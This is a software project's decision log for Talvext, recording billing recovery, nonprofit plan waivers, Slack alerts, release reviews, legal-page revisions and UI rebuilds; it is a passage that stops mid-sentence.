# Talvext — Decision Log

Architectural and process decisions, newest on top. Each entry records what
was decided, why, and what it affects. Add an entry when a choice constrains
future work; do not log routine implementation details.

---

## 2026-12-28 — Billing recovery: a cancel that failed is kept and asked again, and the webhook writes what Stripe holds now

A review of the waiver and deletion work of 27 December found eleven faults
in how billing meets deletion, waivers and late events. All eleven were
checked against the code and all eleven were real. This entry records what
was decided for each, and what was decided against. The schema half is
migration 036.

**Decided: a cancel Talvext owes Stripe is written down before Stripe is
asked, in a table that does not go with the organization.** Deleting an
organization already canceled its subscription first. A cancel that failed
was reported once to the operator channel and then forgotten, because the
billing row that held the subscription id went with the organization a moment
later. If that one report was missed, Stripe kept charging and nothing in the
database knew.

- **`subscription_cancellations`.** One row per subscription, keyed by the
  Stripe subscription id, with why it is owed, how many times Stripe was
  asked, the class of the last failure and when it was done. It has no
  organization column, on purpose. Row level security is on with no policies,
  and only the service role holds any verb.
- **The order is record, ask, stamp.** `cancelRecorded` in
  `src/lib/db/subscription-cancellations.ts` is the one path every cancel
  Talvext makes by itself goes through. A process that dies between the
  record and the ask leaves a row that is still owed.
- **A missing Stripe key is a failure.** The old code skipped the cancel when
  the deployment had no key. A subscription id means somebody is being
  charged, so that case is now recorded and reported like any other failure.
- **The retry rides the daily cost job.** `/api/cron/collect-costs` asks
  Stripe again about every row still owed, after it has stamped its own
  heartbeat. It asks about four at most, the one waiting longest first, gives
  each ask four seconds, and asks about fewer when the pulls left little
  time. A row is closed when Stripe confirms, or says the subscription is
  already gone, which is also what it finds after the operator canceled by
  hand. A row that fails again is reported again that day.
- **The organization is still deleted when the cancel fails.** Clerk has
  already deleted it. Refusing would leave rows nobody can sign in to, and
  Clerk would retry into the same refusal.

**Decided: a checkout paid after its organization is gone is canceled, and
only then.** A checkout opened before a delete could be paid after it. The
webhook then threw on every delivery, Stripe retried for days, and the
customer was charged for an organization that did not exist.

- **`deleted_organizations`.** The Clerk id of each organization this
  database held and deleted, and when. It is what lets the webhook tell
  "deleted here" from "never here".
- **Deleted here: canceled through the recorded path, and the operator is
  told**, because the first invoice may need a refund. Whichever event
  arrives first does it, and the others find it done.
- **Never here: left alone.** A subscription that names an organization this
  database never held may belong to another environment on the same Stripe
  account. The checkout event for one still throws, as before, so Stripe
  retries while a Clerk sync may be in flight.
- **An open checkout session is expired when its organization is deleted.**
  This is best effort. The record above is what catches one that is paid
  anyway.

**Decided: the Stripe sync writes what Stripe holds now, never what an event
says.** Stripe does not promise the order of its events. The sync wrote each
payload as it came, so an update delivered after a delete brought a canceled
subscription back, and an old subscription's event replaced the current one.

- Every handler that writes a subscription's state now reads that
  subscription from Stripe first and writes the answer. The event is used
  for whose subscription it is, which does not change.
- A delete is the one event that needs no second read. It is final, and it
  only ever changes the row that holds that subscription id.
- A subscription that is not alive is never written to a row that does not
  hold it. That is what stops a late update from bringing one back.
- A living subscription that is not the one the row holds is a second
  subscription. If the held one is still alive at Stripe, the newcomer is
  canceled through the recorded path and reported. If the held one has ended
  and its own delete never arrived, the newcomer takes its place.
- A payment failure delivered after the card was fixed writes active, because
  that is what Stripe holds.

**Decided: one open checkout for an organization.** Two admins could each
start a checkout and each pay. `org_billing.checkout_session_id` records the
open session. A second request for the same choice is sent to the same
session. A request for a different choice expires the old session first, so
the latest choice is the one that can be paid. The slot is claimed with a
compare and set in one statement, so Postgres settles two requests that
arrive together, and the loser expires its own session before its address
reaches a browser. A paid session that the webhook has not landed yet stops
a new one. If two subscriptions land anyway, the rule above cancels the
second.

**Decided: a plan grant is read by current members, checked in the
database.** The read policy trusted the organization claim in the token
alone. A person removed from an organization could go on reading its grant,
with the operator's reason, until their token ended. The policy now also
asks `org_members`, through a new helper `is_org_member`, the way
`is_org_admin` already does for billing and the audit log.

**Decided: an admin of an organization over the allowance still reaches
Billing.** The dashboard layout replaced every page of such an organization
with the limit screen. That included the page that cancels its subscription,
while the terms promise cancellation from that page at any time. Billing and
the two confirmation pages under it now stay open to an admin. Every other
page still shows the limit screen, which now links to Billing. A member sees
the limit screen everywhere, as before.

**Decided: both cancel screens name the next plan from one function.** The
billing screen and the cancel confirmation each worked out what an
organization would be on after a cancellation, and disagreed when a waiver
ended before or after the paid period. `projectPlan` in
`src/lib/billing/plan-projection.ts` is now the only place that works it
out. The cancel screen also said systems past the free limit would pause.
They do not, so the sentence is gone.

**Decided: what a waiver covers cannot be bought from a stale form.** The
billing screen hides the upgrade and the add on while a waiver gives the
plan. A form opened before the waiver was granted could still be submitted.
The checkout action, the add on action and the add on confirmation page now
ask again at the moment of the write and refuse. Removing an add on and
canceling are never refused.

**Decided: the operator script writes only when the organization is named
by an id that cannot change.** A rehearsal by status page slug, then the
same command with `--confirm`, could reach a different organization if the
slug changed hands in between. A confirmed run now refuses a slug and
changes nothing. The rehearsal prints the exact command to run, with the
database id and the arguments quoted for a shell. A value that is one
organization's database id and another's slug is refused in both modes, and
the script asks for the Clerk id.

**Decided: a Basic grant cannot carry managed AI answers.** Basic includes
none, so the flag gave nothing while the audit log read "managed AI answers
included". The script refuses the pair, a check constraint refuses it for
any other writer, and the audit screen no longer shows the phrase for an
old Basic entry. The migration clears the flag on any Basic grant that
already has it. That changes nothing an organization had.

**Decided: the terms say what the code does.** Sections 9.4 and 9.8 said an
organization returns to the free plan when a subscription ends. A waived
organization does not, and both now say so. Section 20 says a failed cancel
is asked again until it goes through. The privacy policy says the two new
identifiers are kept, why, and for 30 days. The effective date of the terms
did not change.

**What was decided against.**

- **Putting the retry on the five minute sweep.** It would be asked sooner.
  It would also put a call to Stripe inside the job whose only promise is
  that monitoring is alive, which is the fault the entry of 26 December took
  out of it. A failed cancel waits up to a day. The operator is told at once
  and can cancel by hand.
- **Refusing to delete an organization until Stripe confirms.** See above.
- **Refunding by itself.** A cancel Talvext makes for a late or second
  checkout may follow a paid first invoice. The operator is told to look.
  Moving money stays a person's decision.
- **Canceling every subscription that has no organization here.** Only an
  organization this database deleted counts. Anything else may be someone
  else's.
- **Making grants readable by admins only.** The entry of 27 December chose
  to let every member read the reason for the plan they are bound by. That
  stands. What changed is that a member must still be one.
- **Blocking Billing in the layout by reading the address on the server.** A
  layout is not run again when a person moves between pages inside it, so
  the answer would go stale in both directions. The gate reads the address
  in the browser instead.
- **Editing migration 033.** The policy and the constraint are changed by a
  new migration, as always.

**What this cost.**

- A failed cancel is retried once a day, not sooner, and only on the
  deployment Vercel Cron calls.
- Every subscription event and every checkout now costs one read from
  Stripe, and two when a second subscription has to be compared. If Stripe
  cannot be read, the webhook answers 500 and Stripe delivers again.
- For an admin of an organization over the allowance, pages other than
  Billing are still built on the server and then not shown by the browser.
  It is that admin's own organization, and row level security is unchanged.
  The limit screen is a plan rule and was never the security boundary.
- Two identifiers outlive a deleted organization for 30 days: its Clerk id,
  and the Stripe id of a subscription that had to be canceled.
- The sync now trusts Stripe's answer over the event. A wrong answer from
  Stripe would be written as it is.

**Affects.**
`supabase/migrations/20261228100000_036_billing_recovery.sql`,
`src/lib/db/subscription-cancellations.ts`, `src/lib/db/stripe-sync.ts`,
`src/lib/db/clerk-sync.ts`, `src/lib/db/billing.ts`,
`src/lib/db/plan-grants.ts`, `src/lib/db/audit.ts`,
`src/lib/billing/org-deletion.ts`, `src/lib/billing/plan-projection.ts`,
`src/lib/billing/waiver-view.ts`, `src/lib/billing/org-limit-paths.ts`,
`src/app/api/cron/collect-costs/`, `src/app/api/webhooks/stripe/route.ts`,
`src/app/dashboard/layout.tsx`, `src/app/dashboard/_shell/`,
`src/app/dashboard/settings/billing/`, `src/app/(legal)/_content/`,
`scripts/grant-plan.ts`, `tests/isolation/billing-recovery-isolation.test.ts`,
`tests/isolation/plan-grant-isolation.test.ts`,
`tests/isolation/billing-isolation.test.ts`, `tests/billing-actions.test.ts`,
`tests/billing-screens.test.ts`, `tests/billing-recovery.test.ts`,
`tests/plan-projection.test.ts`, `tests/org-limit-gate.test.tsx`,
`tests/grant-plan-script.test.ts`, `docs/RUNBOOK.md`.

---

## 2026-12-27 — A nonprofit waiver is a plan grant: its own table, written only by an operator script

**Decided: a waived plan is a row in a new table, `org_plan_grants`, and an
organization gets the better of what it pays for and what it was granted.**
The entry of the same day on the terms and privacy pages recorded the waiver
as an offer with no code behind it. The owner chose to build it. This entry
replaces that paragraph.

How it works:

- **One place decides.** `resolveEntitlements` in
  `src/lib/billing/entitlements.ts` already turned the billing row into
  limits. It now takes the organization's open grant as well and answers with
  the better of the two, limit by limit. A gate that asks about one
  organization goes through `getEntitlements`, which now reads the grant too,
  so the system limit, the managed AI count and the billing screens did not
  change how they ask. Three places resolve many organizations at once: the
  organization allowance, the daily digest and cloud cost collection. Each now
  reads the open grants beside the billing rows and hands both to the same
  resolver.
- **The better of the two, never the lower.** A grant below the paid plan
  changes nothing. A grant above it raises the limits and leaves the
  subscription alone. A grant that was revoked, or whose end date has passed,
  gives nothing.
- **Migration 033.** One table, with row level security on in the same
  migration, a partial unique index, a guard trigger, an audit trigger, and
  two new words in the audit vocabulary.

**Why a separate table and not a column on `org_billing`.** The Stripe webhook
writes the plan and its limits on `org_billing`, and writes them again on
every event. A waiver stored there would last until the next event, and a
canceled subscription would erase it. A field the webhook is told to skip would hold
only as long as nobody forgets the rule. A table the webhook never names
cannot be erased by it. The isolation suite proves that with real events: the
billing row goes to canceled and free, and the organization is still on the
granted plan.

**Why a script and not a screen.** Every signed in person in this app is a
member of some organization, and no role sits above the organizations. A
screen for waivers would have needed a new kind of user, a way to become one,
and a policy that lets that user write across tenants. That is the most
dangerous thing this codebase could contain, built for something done a few
times a year. `scripts/grant-plan.ts` runs from the operator's terminal with
the service role key, which the operator already holds. It prints what it
will do and writes nothing without `--confirm`. It refuses a grant with no
reason. It never prints the key, and it names the database it is pointed at
before anything else.

**What keeps a grant honest.**

- **No user session can write one.** `authenticated` holds select and nothing
  else, and `anon` holds nothing. An organization cannot grant itself a plan,
  extend one, or undo a revocation. Members read their own organization's
  grant, because the plan binds all of them, so the reason is written for them
  to read.
- **The service role is held back too.** It holds select, insert and update,
  and neither delete nor truncate. A trigger makes a grant unchangeable after
  it is written, except for one revocation, which needs a name and a reason.
  The database stamps both times. To change a grant the operator revokes it
  and grants again, and both rows stay.
- **Two open grants for one organization cannot exist.** A partial unique
  index on the organization, over rows not yet revoked, refuses the second.
  "Open" means not revoked. An index cannot depend on the clock, so a grant
  past its end date still holds the slot until it is closed. The resolver
  ignores it from the moment it ends, and the script closes it before it
  writes the next one.
- **Every grant and every revocation is in the organization's audit log.** A
  trigger writes it in the same transaction, so there is no way to grant
  without the entry. Admins read "Plan waived by Talvext" and "Plan waiver
  ended by Talvext", with the plan and the end date. The operator's reason
  stays on the grant row. A grant that simply reaches its end date writes no
  second entry: the first one already carries the date.

**What a waived organization gets, and what it does not.** It gets the plan's
limits: organizations, systems, the daily digest, and cloud costs on Business.
It does not get managed AI answers. Those are made on the platform's own
provider key, and every one costs the operator money. So a waived organization
runs the assistant on its own provider key, as the README has said since the
offer was made. A grant can carry the plan's managed answers when the operator
passes `--managed-ai`. The flag is off unless given, it is printed before the
write, and it is recorded in the audit entry. An organization that pays for
managed answers keeps them, with or without a grant.

**Deleting an organization still works, and still cancels what is paid.** The
grants go with their organization by cascade, which is the one delete the
guard trigger allows. The step that cancels a subscription before the delete
reads the subscription from `org_billing` and never asks what plan is in
force, so a waived organization that also pays is canceled in Stripe like any
other. The isolation suite runs the real delete against both cases.

**The billing screen says so.** A waived plan shows the status "Waived", the
words "Waived by Talvext" with the end date or "No end date", a price of $0
when nothing is paid, and what happens after the end date. The card that asks
an organization to upgrade is not shown while a waiver gives the plan. An
organization that pays and is also waived is told it can cancel and keep the
plan. Everything about paying, canceling and the add on reads the paid plan
and not the effective one, so a waived organization is never offered a
cancellation for a subscription it does not have.

**What this cost.**

- A grant is made from a terminal by someone holding the service role key.
  There is no approval record beyond the reason, the name typed with `--by`,
  and the issue the request arrived in.
- The name recorded as the granter is typed by the operator. It is a label,
  not a signed in identity. The audit entry shows the actor as System.
- A waived Basic organization that wants to pay for Pro has no button for it
  while the waiver is in force. It asks, and the operator revokes or raises
  the grant.
- The audit vocabulary block in this migration reads the constraint in both
  spellings Postgres has used for it. The block copied from migration 031
  could not read what 031 itself left behind, and raised. A later migration
  that adds an audit word should copy the block from 033.

**Affects.** `supabase/migrations/20261227120000_033_org_plan_grants.sql`,
`src/lib/billing/entitlements.ts`, `src/lib/billing/waiver-view.ts`,
`src/lib/db/plan-grants.ts`, `src/lib/db/audit.ts`,
`src/app/dashboard/settings/billing/`, `scripts/grant-plan.ts`,
`tests/isolation/plan-grant-isolation.test.ts`,
`tests/billing-entitlements.test.ts`, `tests/billing-waiver-view.test.ts`,
`tests/grant-plan-script.test.ts`, `README.md`, `docs/RUNBOOK.md`.

---

## 2026-12-27 — Alerts go to three channels and no more, and Slack is free on every plan

**Decided: alerts go to email, Discord and Slack. Those are the three, and
there is no fourth.** The owner settled the list today. A request for another
channel is a new decision, not a small addition. Email and Discord have
shipped since F10. Slack is built now, beside them.

**Decided: Slack is free on every plan. This overrides the BRD.** The BRD
(F10, and the plan table) made Slack a paid feature, on the reasoning that a
team using Slack is a business buyer. The same document says, as principle
P6, that email and Discord alerts are never gated, because they are how a
customer finds out their site is down. The owner decided today that Slack
belongs with them. P6's reasoning covers it: an office on the Free plan that
works in Slack would otherwise hear nothing in the place it actually looks.
So there is no entitlement for Slack and no plan check anywhere in the code
or the schema. Where the BRD says otherwise, this entry supersedes it.

**Decided: Slack is built the way Discord is, with no second pattern.**

- **One column.** `slack_webhook` sits beside `discord_webhook` on
  `org_notification_settings` (migration 034). Same reach: an admin of the
  organization reads and writes it, a member reaches nothing, another
  organization reaches nothing, and the row has no delete.
- **One place alerts fan out.** `dispatch.ts` sends to Slack everywhere it
  sends to Discord: an outage opening, reopening or closing, a certificate
  warning, and the three cloud cost alerts. Like Discord, Slack has no toggle.
  Saving an address is the opt in and clearing it is the opt out.
- **The channels are independent.** Each is tried in its own block. A channel
  that fails is logged by a status line and the others still send.
- **The words are written once.** The Slack message is made from the Discord
  card for the same alert, so the two cannot drift apart. The card's color is
  dropped. The state is in the words ("is down", "recovered", "has expired"),
  which keeps the rule that status is never carried by color alone.
- **The message shape is Slack's own.** A plain `text` plus `blocks` of
  section blocks, as Slack's incoming webhooks guide shows it. The `text`
  alone carries the whole alert.

**Decided: a Slack address is checked strictly, in three places.** Only
`https://hooks.slack.com/services/` followed by letters, digits and slashes
is accepted. Plain http is refused. So is any other host, a host that only
looks like Slack, an address carrying a user name or password, a port, and
any other path. A query string is dropped.

Why so narrow: a webhook address is not only a setting. Talvext's server
makes a request to whatever is stored there. A loose check would let an admin
point that request at an internal address or at a cloud metadata service, and
learn from the test button whether something answered. Pinning the host
removes the question.

Why three places: the form refuses a bad address in words before saving. The
sender checks again before every post and makes no request at all when the
check fails, because the form is not the only way a row can be written. And
the column carries a check constraint with the same rule, because an admin
session can reach the database API directly and skip the application. The
Discord column has only the first of the three. Slack does not copy that gap.

The sender also refuses redirects and gives up after five seconds, so a slow
Slack cannot use up the sweep's time.

**Decided: the landing page lists Slack as live, inside the alerts row.** The
"not yet" row for Slack is gone, and nothing replaced it, so that list is
empty and the count sentence above the table no longer mentions it. The
alerts row now reads "Alerts by email, Discord and Slack", which keeps the
table at three rows. Its check in `tests/landing-copy.test.ts` asks for a
sender for each channel and for the fan out to call all three.

**What this cost.** An address on any other Slack host is refused, including
Slack's separate government service and the workflow trigger addresses, which
take a different message. The address is shown in full to an admin on the
settings screen and is stored as plain text, which is how the Discord address
is handled. It is admin only, it is never logged, and a change is recorded in
the audit log by column name without the value.

**Open, and the owner's to decide.** Whether to mask both webhook addresses on
the settings screen. Whether to give the Discord sender the same time limit
and the Discord column the same constraint. Whether the test button needs a
rate limit, which neither channel has today.

**Affects.** `supabase/migrations/20261227230000_034_slack_webhook.sql`,
`src/lib/notifications/slack.ts`, `src/lib/notifications/dispatch.ts`,
`src/lib/db/notification-settings.ts`,
`src/app/dashboard/settings/notifications/`,
`src/app/(legal)/_content/`, `src/app/_landing/copy.ts`,
`tests/landing-copy.test.ts`, `tests/legal-pages.test.ts`,
`tests/slack.test.ts`,
`tests/slack-settings.test.ts`,
`tests/isolation/notification-settings-isolation.test.ts`.

---

## 2026-12-27 — Two reviews before release: an organization that could not be deleted, a plan that kept charging, and docs cut back to what the code does

**Decided: the release was held until two independent reviews of the branch
were answered.** Both reviewers read the same four commits and both said not
ready. Every finding was checked against the code before anything changed.
What follows is what was real, what was done, and what was declined.

**Two faults in the product, both fixed.**

- An organization that held a stored AI key could not be deleted. The key
  trail writer from migration 007 records the acting admin and refuses a row
  without one. The webhook that deletes an organization has no acting admin,
  so the cascade was refused and the whole delete rolled back. Migration 035
  has the writer skip when the organization itself is going, which is the rule
  the audit log writers have followed since migration 013. The test for this
  case had ignored a refused key insert, so it deleted an organization that
  never held a key. It now adds the key as an admin and checks it is there.
- Deleting an organization did not cancel its paid plan. The billing row
  cascades away with the organization, so nothing remembered that Stripe was
  still charging. The subscription is now canceled before the delete. If
  Stripe refuses, the organization is still deleted, because the sign in
  provider has already removed it, and the operator channel is told which
  subscription to cancel by hand. That report carries the subscription
  identifier. It is the one place such an identifier is logged, and the
  privacy page says so.

**Two faults in the assistant, both fixed.** A long conversation could send an
old window of messages in place of the newest forty. A ticket draft could go to
the first provider on the list when another provider had answered. Each has a
test that fails on the old behavior.

**The docs and legal pages claim less.** About thirty statements were tightened.
The ones that matter most:

- The outside watcher is scheduled every 30 minutes and does not run that
  often. Measured over 1,126 scheduled runs from July 30 to December 27, the
  median gap in recent months was five to six hours, and the job was switched
  off by its host for 48 days from November 8 for inactivity. The docs state
  the measured figures. A scheduler outside that host calling the same check
  would fix it and is not built.
- The Azure connection uses the built in Cost Management Reader role, which
  reads costs and also allows opening support requests. The docs name the role
  and no longer say it can change nothing.
- A public status page is public in full. Anyone can find which organizations
  have one, and history older than the page shows can be read from the
  database. The privacy page says so. Bounding it would take a migration and
  is not done.
- The list of outside services names the code host, the outside scheduler and
  the operator error channel, and says that monitoring sends requests to
  addresses the customer chose.
- The legal tests read the real constants, so changing a limit in code without
  changing the page fails the build.

**Declined, with reasons.**

- Both reviewers asked for a different shape for the faint marks that stand
  for checks not yet run. The owner approved that look, and the marks differ
  from an answered mark by lightness and not by hue alone. Left as approved,
  and raised with the owner.
- Enlarged touch targets follow the primary pointer. A laptop whose main
  pointer is a mouse and which also has a touch screen keeps mouse sizes.
  Treating any touch screen as touch first would enlarge every control on
  those laptops, which is the worse trade.
- The sentence on the legal pages that calls the service free was left word
  for word. Changing it is the owner's decision.

**Recorded so it is not lost.**

- One older entry in this log was reworded in place earlier today, to remove
  the name of the owner's other business at his request. The decision it
  records is unchanged. Dated entries are otherwise left as written.
- The terms promise notice of a material change. On the day of this release
  the live database held four organizations, none on a paid plan, and one
  recorded acceptance of the terms. No notice was sent. The runbook now has a
  section on how to send one by hand.
- The checkout records the latest acceptance of the terms for an organization
  and overwrites the one before. Keeping every acceptance would need its own
  table.
- A ticket draft made from a conversation travels in the address of the page,
  and so does what a person typed when a form comes back with an error. The
  privacy page discloses it. Holding drafts on the server for a short time
  would remove it and needs a migration.

---

## 2026-12-27 — The landing page rebuilt: the product's own sentences over renders of the real screens, a moving background that stays, and a page that cannot make a sound

**Decided: the landing page is rebuilt from the mock the owner approved.** The
headline is "Your office IT, in plain sentences." Every signed in screen opens
with one sentence that says the state of things, so the page is those
sentences, each set large above the screen that says it. The order is the
hero with the dashboard, then Systems, Outages, Get support, Tickets,
Documents, Cloud costs, Also live, Price, How it is built and Your office.

**Decided: the pictures are renders of the real screens, and a test holds the
words to them.** Each picture is the real component drawn with sample data for
Northwind Legal, a made up law office, and the page says so under the first
picture. The capture step reads each screen's heading and opening sentence
from the page it drew and writes them, with every picture's size, to
`src/app/_landing/shots.ts`. `tests/landing-copy.test.ts` fails when a
sentence in `src/app/_landing/copy.ts` is not one the screen showed, when a
picture is missing, or when a file's real size differs from the size the page
declares. The example of the assistant answering is typeset and labeled as an
example. It is not a picture of a chat. The four old pictures are deleted.
Each picture ships as WebP in three cuts, for a phone, a tablet and a wide
screen, each at two densities, with its width and height in the markup so
nothing jumps while it loads.

**Decided: the moving background stays, at the owner's request.** It is the
same video and the same poster frame, hidden from assistive technology. What
changed is where it sits and when it loads. It is now behind the hero only
and fades into the page partway down the first picture, where before it was
pinned behind everything. The poster is what paints first. The video is
fetched only after the page is running, and only when it will play. For a
visitor who asked for reduced motion, or who has data saving on, it is not
fetched at all and the hero stays still. The old page did not do that: it
played for everyone. A button under the hero text stops and starts it, which
WCAG 2.2.2 asks of anything that moves for more than five seconds, and it
stops by itself while the hero is off screen. The words over it hold at least
4.5 to 1 against the brightest pixel behind them in any frame, measured every
half second of the video at eight widths.

**Decided: the page is silent by construction, and a test keeps it so.** The
video file holds one picture track and no sound track. A test reads the file's
own structure and fails if a sound track ever appears. The same test file
holds the element to `muted` with no controls, and fails on any audio element
or audio code under `src/app/page.tsx` or `src/app/_landing`.

**Decided: the page is shorter than the mock, at the owner's request.** The
separate Dashboard section is gone, because the hero already shows the
dashboard and its sentence. The Also live table went from eight rows to four: three that are live and one that is not built yet.
Each row that left was checked so that no claim elsewhere on the page was left
leaning on it.

**Decided: the copy says only what the code does.** Four corrections from the
mock. The assistant answers everyday IT questions and uses the published
documents the asker may read, naming the ones it used, so the page no longer
says it answers only from documents. The nonprofit offer says the price is
waived, that each organization is approved by hand, and that the way to ask is
an issue on the public repository. It promises nothing about later plans.
Alerts are email and Discord, an outage opens after two failed checks in a
row, and the five minute check is true on the free plan. The cloud costs
sentence is the one the real screen writes for the sample subscription. Every
row of the Also live table maps to a check in the test file, and so does the
one row that says "not yet".

**Decided: the page does not link to the pricing page.** That page is public,
but `tests/pricing-page.test.ts` already holds the landing page to not linking
it while billing runs in test mode. The Price section says what the free plan
covers, from the same limits the code enforces, and that nobody is charged
yet.

**What it affects.** The landing page has its own footer now, with the same
legal links as the shared one, and a test ties the two lists together. The
header's wide layout starts at 900 pixels. The share image keeps the shorter
line "IT, in plain sentences", because the full headline does not fit the
width the share image test allows. When Slack alerts merge, the "not yet" row
for Slack must move to the live rows: its check fails on purpose the moment
any Slack code appears under `src/lib/notifications`.

---

## 2026-12-27 — Terms and privacy revised for AI use and New York law, a nonprofit offer with no code behind it yet, and the docs rewritten

**Decided: the terms of service and the privacy policy are revised, and the
notice that no attorney has reviewed them stays.** The owner asked for the two
pages to cover how the assistant uses AI and what New York law expects of a
small service run from New York. The earlier decision still binds: the notice
at the top of both pages comes off only when an attorney has reviewed them.

What changed on the pages:

- **Every statement was checked against the code.** Two sentences from August
  were false and are gone: alerts by text message, and a data export tool.
  Neither exists.
- **AI use has its own section on each page.** The assistant is software and
  not a person. Its answers can be wrong. The privacy page says what is sent to
  which provider and under whose key, what Talvext keeps, and that admins can
  read conversations. Talvext has no model and trains none.
- **New York.** Governing law and venue were already New York. The pages now
  describe the real safeguards, promise breach notice as the law requires,
  state renewal and cancellation plainly, and say that the service is not
  built for student records and is not an Education Law 2 d agreement.
- **The processor list is generated.** `PROCESSORS` in the privacy content
  file is the list on the page, and a test fails when the code calls an
  outside service that the list does not name.
- **The effective date moved to 2026-12-27.** It is also the version the
  checkout records, so an acceptance from this day on names these words.

**Open, and the owner's to decide.** Whether existing admins are told of the
change by email. The legal name on the terms. Whether to offer schools a data
agreement. An attorney's review.

**Decided: schools, charities and other nonprofits may use Talvext with the
price waived, each one approved by the owner by hand.** They ask by opening an
issue on the repository. **This is an offer and not yet a feature.** Billing
is written only by the Stripe webhook, and there is no comped plan, no
override and no operator tool. Until one exists, a waiver means a manual step
by the owner. Building the grant path, with an audit entry, is queued.

**Decided: the public documents carry no tool credit, and history is left
alone.** The README, the architecture document, the technical write up, the
demo script and the runbook were rewritten to match the code as it is, with
every number counted again, and a one page summary was added at
`docs/SUMMARY.md`. The paragraph crediting a coding tool is gone from the
README, and the footer line is gone from four old pull request descriptions.
Old commit messages were not rewritten: that would mean forcing a new history
onto the main branch, which this project does not do.

**Affects.** `src/app/(legal)/_content/`, `tests/legal-pages.test.ts`,
`README.md`, `docs/`.

---

## 2026-12-27 — Every signed in screen rebuilt to the approved look, from one shared kit

**Decided: the look the owner approved on the local preview is what the real
screens are, and they are all built from one small kit.** Until now only the
dashboard carried that look. The screens approved beside it were hand written
sketches with sample data, so the live app still showed the older card layout
on Get support, My requests, Tickets, Documents, Inventory, Systems, Outages
and the pages behind each row. The owner reviewed the live site, found it did
not match what had been approved, and asked for the approved screens to be the
real ones.

What was done:

- **One kit.** `src/app/dashboard/_shell/table.tsx` holds the head of a
  screen (one h1, one sentence that says where things stand), the segmented
  filters with their counts, the glass panel a table sits on, and the cell,
  link and pill classes. The dashboard was the source; it now imports them
  like every other screen.
- **Pages decide, screens draw.** Each `page.tsx` fetches and decides. The
  markup lives in a pure `...Screen` component in the route's `ui.tsx`, which
  takes values and server actions as props and can be rendered in a test with
  no session and no database. That is also how the local preview is made: the
  same components, rendered with sample data.
- **Nothing drawn that is not real.** A control in a sketch with nothing
  behind it in the app was left out: topic chips and routing to teams, adding
  a picture, a board view of tickets, departments on documents, an owner on an
  outage. The sketch line "goes to the right team" became "goes straight to
  your IT team", because there are no teams yet.
- **Documents is a file organizer.** The owner asked for this after seeing the
  flat table. A folder is the document's category, opened in place with the
  browser's own disclosure element, so it works with no script and with the
  keyboard. The row of category pills is gone because the folders are the
  categories; an address that carries `category` still narrows the list.
- **The recent checks strip stays, and says more.** The owner asked to keep
  it on Systems and to add it to the dashboard. A check that answered is a
  solid mark and one that failed is a hollow mark of the same height, so the
  strip no longer relies on color, and a hidden sentence gives the same
  checks in words. A short history keeps the full width, with a faint mark
  for each check that has not happened yet.
- **Sentences only claim what the data supports.** "Your one system is not
  down" was wrong for a system that had never been checked or was paused. The
  sentences on Systems and on the dashboard are now built from all four
  counts and say "up" only for what is up.
- **One clock.** Lists and the pages behind them show the organization's
  time in the same words. The detail pages used to show UTC.
- **A phone keeps the data.** Where a column is hidden on a narrow screen,
  its value rides in the quiet line under the row's name.
- **Product words.** People read "system" and "outage". The outage timeline
  now writes its events in those words, and the three sentences already
  stored in the old wording are translated when shown. Alert emails and
  Discord messages still say "monitor"; that is a separate change.

An outside review of the first pass found two faults that would have blocked
it (the false all clear above, and the missing category control, which was
answered by the folders) and thirteen lesser ones, which were fixed before the
branch was pushed. Not rebuilt in this pass: the settings screens, the
assistant chat, and the add and edit forms.

---

## 2026-12-27 — Sixteen look and feel rules, and the sign in page rebuilt to meet them

**Decided: the site is held to sixteen rules about how it looks and moves,
each one measured before and after, and each one kept by a test where a test
can keep it.** The rules came from the owner as a list: shared vertical edges,
a title and preview picture per page, smooth or no animation, one family of
grays, no wrapped buttons or short headings, no striped gradients, a slashed
zero in code text, overlapping things fading as one, readable contrast, a
visible focus ring, no sideways scroll, no thin weights, errors in words,
nothing jumping during load, tinted shadows under colored things, and hanging
opening quotes.

Measured on the live site at 320, 390, 768 and 1440 pixels before any change,
nine of the sixteen already held: grays, contrast, focus, sideways scroll,
thin weights, errors in words, reduced motion, the group fade, and the
slashed zero. What did
not hold, and what was done:

- **Nothing jumps while loading.** The sign in page shifted by 0.40 on a
  320 pixel phone (0.1 is the line for a good page), because the form mounts
  late into a vertically centered column. The page now hangs from the top,
  the form's place is held at its measured height from the first frame, and a
  placeholder with the same heading fills it until the form arrives.
- **Link previews.** No page had Open Graph or Twitter tags, and eight signed
  in pages shared two titles. Every page now has its own title, and each of
  the eight public routes has its own preview picture, drawn from one
  template in the brand's colors (`src/lib/share-image.tsx`).
  `src/lib/meta.ts` fills the tab title and the preview from the same pair of
  strings. The site's address comes from the variables Vercel sets itself,
  so there is nothing to configure: the production domain in production, the
  deployment's own address on a preview.
  The status page's picture is the same for every organization and reads
  nothing from the database. One that carried the organization's name would
  answer for a slug whose page answers 404. Checking that turned up an older
  fault of the same kind: an organization with no monitors got its name in
  the tab title of a page that then answered 404. The page, its title and
  its preview now ask one question, `isPublicStatusPage`.
- **Wrapping.** Six headings and one button broke onto two lines at phone or
  narrow card widths. Each display size now has a floor measured against its
  longest heading at 320 pixels. The pricing button "Start free, upgrade
  inside" became "Start free" with "Then upgrade inside." as a note under it.
- **Code text.** Already held: rendered and looked at, Geist Mono draws its
  zero with a slash by default. Mono text now also asks for the slashed zero
  outright, through the variable Tailwind's own numeric utilities compose
  from, which covers a device that falls back to its own mono face.
- **Shadows.** The blue pill carried a plain black drop shadow. It now
  carries a navy one.
- **Gradients.** The signed in background has a fine grain laid over its
  three lights, which is what the sign in background already did.
- **Hanging quotes.** Set on headings and quotations. Only Safari supports
  the property today, so `.hang-quote` is a fallback for a line known to open
  with a quote. No page currently opens a line with one.

**The sign in page was redesigned in the same pass, at the owner's request.**
What changed and why:

- The placeholder logo was a three quarter ring, which reads as a loading
  spinner on the one page where a spinner means "wait". The mark is now a
  solid T with its foot cut on a diagonal. A first draft ended the crossbar
  in a round status light; an outside review said it would read as a broken
  T at small sizes, and drawn at 16 pixels beside four alternatives it did.
- The heading was the wordmark alone. It is now a sentence, "Sign in to
  Talvext", and the brand sits small in the corner as the way home.
- A first draft split the screen and put a statement pane beside the form.
  The same review called that the most recognizable template in the genre,
  and it was right: the pane said nothing a person signing in needs. The page
  is one column on the same lit background as the signed in screens, so
  signing in does not change rooms.
- Field labels are visible. They had been hidden in favor of placeholders,
  which disappear the moment someone types or a password manager fills the
  field.
- Everything shares one left edge, the provider's own two lines included.
  Those alignment rules carry the shell's own class, so the profile and
  organization dialogs inside the app, which use the same widget classes,
  keep the provider's layout.

**Not changed, on purpose.** The "Secured by Clerk" line and the "Development
